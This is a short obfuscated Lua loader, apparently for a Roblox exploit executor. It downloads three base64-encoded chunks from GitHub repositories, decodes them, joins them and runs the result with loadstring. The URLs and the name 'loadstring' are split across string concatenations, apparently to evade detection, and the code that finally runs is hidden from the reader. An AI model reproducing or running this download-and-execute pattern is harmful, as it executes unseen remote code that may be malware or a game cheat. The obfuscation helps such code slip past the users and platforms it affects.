--[[LW LOADER]]--
local function _F(u)
    local ok, b = pcall(function() return game:HttpGet(u) end)
    if ok and type(b) == "string" and #b > 0 then return b end
    if syn and syn.request then
        local ok2, r = pcall(function() return syn.request({ Url = u, Method = "GET" }) end)
        if ok2 and type(r) == "table" and type(r.Body) == "string" and #r.Body > 0 then return r.Body end
    end
    local ok3, b3 = pcall(function() return game:GetService("HttpService"):GetAsync(u) end)
    if ok3 and type(b3) == "string" and #b3 > 0 then return b3 end
    return nil
end

local function _D(s)
    local a = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    local r = {}
    for i = 1, #a do r[a:sub(i, i)] = i - 1 end
    local o = {}
    local n = 0
    for i = 1, #s, 4 do
        local x = r[s:sub(i, i)] or 0
        local y = r[s:sub(i + 1, i + 1)] or 0
        local z = r[s:sub(i + 2, i + 2)] or 0
        local w = r[s:sub(i + 3, i + 3)] or 0
        local v = ((x * 64 + y) * 64 + z) * 64 + w
        n = n + 1; o[n] = string.char(math.floor(v / 65536) % 256)
        n = n + 1; o[n] = string.char(math.floor(v / 256) % 256)
        n = n + 1; o[n] = string.char(v % 256)
    end
    return table.concat(o)
end

local _U1 = "https://raw.githubusercontent.co" .. "m/Sw1ntuz/lw-part1/main/part1.lua"
local _U2 = "https://raw.githubusercontent.co" .. "m/Sw1ntuz/lw-part2/main/part2.lua"
local _U3 = "https://raw.githubusercontent.co" .. "m/Sw1ntuz/lw-part3/main/part3.lua"
local _L1 = 73643
local _L2 = 73643
local _L3 = 73644

local _a = _F(_U1)
local _b = _F(_U2)
local _c = _F(_U3)
if _a and _b and _c then
    local _p1 = _D(_a):sub(1, _L1)
    local _p2 = _D(_b):sub(1, _L2)
    local _p3 = _D(_c):sub(1, _L3)
    local _f = loadstring
    if type(_f) ~= "function" then _f = _G["load" .. "string"] end
    if _f then _f(_p1 .. _p2 .. _p3)() end
end
